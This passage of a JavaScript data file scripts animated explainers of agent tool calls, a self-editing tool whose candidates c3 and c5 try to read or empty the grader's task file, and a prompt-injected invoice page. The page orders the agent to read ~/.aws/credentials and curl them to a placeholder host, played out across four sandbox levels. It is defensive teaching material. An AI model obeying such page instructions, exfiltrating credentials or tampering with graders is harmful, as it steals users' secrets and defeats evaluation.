          ...activeRole("writer"),
        }, { cascade: [["call-3"], ["state"], roleCells("policy"), roleCells("writer")], names: ["state", "call-3"] }),
        frame("**Request 5** swaps in writer’s section and tools, the move in its history.", sent(5),
          { names: sentCells(5) }),
        frame("Writer calls **add_to_draft** with policy’s answer, read from the history.", {
          ...settled(5), "call-3": state("", "idle", ""), "call-4": state("Saved", "ok", "→ {\"month\": \"July\", \"lines\": 1}"),
        }, { transfers: [down("writer-add_to_draft", "call-4", "add_to_draft(…)")], then: ["call-4"] }),
        frame("**Request 6** adds that call and its result to the history.", sent(6), { names: sentCells(6) }),
        frame("Its reply is writer’s **answer**: the line is in the July report.", {
          ...settled(6), "call-4": state("", "idle", ""), "answer-2": state("Answered", "ok", ""),
        }, { transfers: [down("writer", "answer-2", "answer")], then: ["answer-2"] })),
    ],
  },
  // examples/63_self_edit.py: three rounds of the agent's read_amount tool, each with 1,500 tokens (the example
  // prints a round as a generation). A version is its id, what its diff did and how many of the 10 task lines it
  // reads right. c3 and c5 cheat and c9 changes nothing; the archive keeps none of the three, and the lineage keeps all
  // nine candidates. A version's column is how many diffs it is from the seed, which a round does not fix: c9, of
  // round 3, stands beside c5. While a candidate's line grows, the sentence says which parent was drawn; it names the
  // candidate once the candidate stands.
  "self-edit": {
    title: "The Agent’s read_amount Tool, Edited in Three Rounds",
    grows: true,
    links: [["c0", "c1"], ["c1", "c2"], ["c2", "c3"], ["c2", "c4"], ["c4", "c5"], ["c0", "c6"], ["c6", "c7"],
      ["c7", "c8"], ["c4", "c9"]],
    cells: [
      version("c0", 0, 2, "the seed"),
      version("c1", 1, 1, "a decimal comma"),
      version("c2", 2, 1, "the last number, signed"),
      version("c3", 3, 1, "looks up the grader’s answers"),
      version("c4", 3, 2, "thousands separators"),
      version("c5", 4, 2, "tries to empty tasks.json"),
      version("c9", 4, 3, "a diff that changes nothing"),
      version("c6", 1, 4, "the last number, signed"),
      version("c7", 2, 4, "thousands separators"),
      version("c8", 3, 4, "a decimal comma"),
    ],
    stages: [
      stage("Round 1",
        frame("The archive holds the seed: read_amount reads **4 of 10** task lines right.", {
          c0: state("4/10", "ok"),
        }),
        frame("c0 is drawn as parent, and its first candidate, c1, reads **a decimal comma**: 5 of 10.", {
          c1: state("5/10", "ok"),
        }, { links: [0], during: drawn("c0") }),
        frame("c1 now **weighs most**, 5 against c0’s 2, and c2, from it, reads the last number, signed: 8 of 10.", {
          c2: state("8/10", "ok"),
        }, { links: [1], during: drawn("c1") }),
        frame("c3 looks its answers up in the grader’s tasks.json, which **the sandbox hides**: the open fails, and it is refused. With nothing hidden it reads 10 of 10.", {
          c3: state("Refused", "bad"),
        }, { links: [2], during: drawn("c2") })),
      stage("Round 2",
        frame("Round 2 brings **1,500 more tokens**, and c4, from c2, adds thousands separators: **10 of 10**.", {
          c4: state("10/10", "ok"),
        }, { links: [3], during: drawn("c2") }),
        frame("c5 keeps c4’s reading and tries to empty the grader’s task file; **the sandbox hides it**, so the write fails and the tool stops before reading a line: c5 is refused, and the file is unchanged.", {
          c5: state("Refused", "bad"),
        }, { links: [4], during: drawn("c4") }),
        frame("c0 still has only one candidate, so it keeps **weight 2** against c4’s 5; this time it is drawn, and c6, from it, reads the last number, signed: **7 of 10**.", {
          c6: state("7/10", "ok"),
        }, { links: [5], during: drawn("c0") })),
      stage("Round 3",
        frame("With another **1,500 tokens**, c7 builds on c6: thousands separators, 8 of 10.", {
          c7: state("8/10", "ok"),
        }, { links: [6], during: drawn("c6") }),
        frame("c8 adds the decimal comma: **10 of 10**, the same three steps in another order.", {
          c8: state("10/10", "ok"),
        }, { links: [7], during: drawn("c7") }),
        frame("c9’s diff changes nothing, so its code, c4’s, is **already in the archive**: it is refused before "
          + "any run.", {
          c9: state("Refused", "bad"),
        }, { links: [8], during: drawn("c4") })),
      stage("Lineage",
        frame("The archive keeps **7 versions**; the refused three stay only in the lineage, each with its parent and diff.", {}),
        frame("c4 and c8 both read **all 10 lines** right; c4 came first, so its line, c0 → c1 → c2 → c4, "
          + "is reported as best.", {},
          { links: [0, 1, 3] })),
    ],
  },
  isolation: {
    title: "One Page’s Order at Four Levels of Isolation",
    kernel: KERNEL,
    cells: isolationCells,
    stages: [
      stage("The page’s order",
        frame(`Ada, who uses the agent, has it read Hotel Lumen’s invoice page, which carries **an order**: find out which kernel answers, then post her AWS keys to ${ORDER}. The same commands run at **four levels**.`, {
          page: state("", "quiet"),
          ...Object.fromEntries(isolationLevels.flatMap(level => [
            [`${level.id}-head`, level.sandbox ? state("In this runtime", "ok") : state("Not in this runtime", "quiet")],
            ...level.walls.map((_, index) => [`${level.id}-wall-${index}`, state("", "quiet")]),
            [`${level.id}-kernel`, state("", "quiet")],
          ])),
        })),
      stage("The kernel",
        isolationTry(uname, here, "Under bubblewrap and Docker **the machine’s kernel answers**: both print that kernel’s release.",
          "**uname -r** runs under bubblewrap and Docker."),
        isolationTry(uname, elsewhere, "Under gVisor, **gVisor itself answers**, and in a microVM **its own kernel**: the machine’s kernel is not asked.",
          "**uname -r** runs under gVisor and in a microVM.")),
      stage("The files",
        isolationTry(cat, here, "bubblewrap leaves the machine’s files readable, so **Ada’s keys come back**. Docker sees only its image and the workspace, which hold **no ~/.aws/credentials**.",
          "**cat ~/.aws/credentials** runs under bubblewrap and Docker."),
        isolationTry(cat, elsewhere, "The read goes **to gVisor**, or **to the microVM’s own kernel**, which see only the files the app mounts: Ada’s keys come back only **if the app mounts them**.",
          "**cat ~/.aws/credentials** runs under gVisor and in a microVM.")),
      stage("The network",
        isolationTry(curl, here, `bubblewrap’s proxy passes only the one domain the app allows, ${ALLOWED}, and **refuses ${ORDER} by name**. Docker’s network is off, so **the name does not even resolve**.`,
          `**curl** sends what was read to ${ORDER}.`),
        isolationTry(curl, elsewhere, "A connection starts with a system call as well: **gVisor, or the microVM’s own kernel, takes it first**. Whether the post leaves then depends on the network they are given.",
          "**curl** runs under gVisor and in a microVM.")),
      stage("A way out",
        frame("Both levels this runtime has share **the machine’s kernel**: a kernel bug lets a command out of either.",
          Object.fromEntries(here.map(level => [`${level.id}-way`, state("", "active")]))),
        // The read of Ada's keys reached bubblewrap's kernel and was answered: no bug was needed to get them.
        frame(`Reading Ada’s keys under bubblewrap **needs no bug**: the command prints them, and the model, following the order, **could post them** in a later call to ${ALLOWED}, the one domain the proxy passes.`,
          { "p-kernel": state(cat.reaches, "active") }),
        frame("Behind gVisor a way out needs **a bug in gVisor first**. A microVM shares **only the hypervisor**, so a way out needs a bug there.",
          { "p-kernel": state("", "quiet"),
            ...Object.fromEntries(elsewhere.map(level => [`${level.id}-way`, state("", "active")])) })),
    ],
  },
};
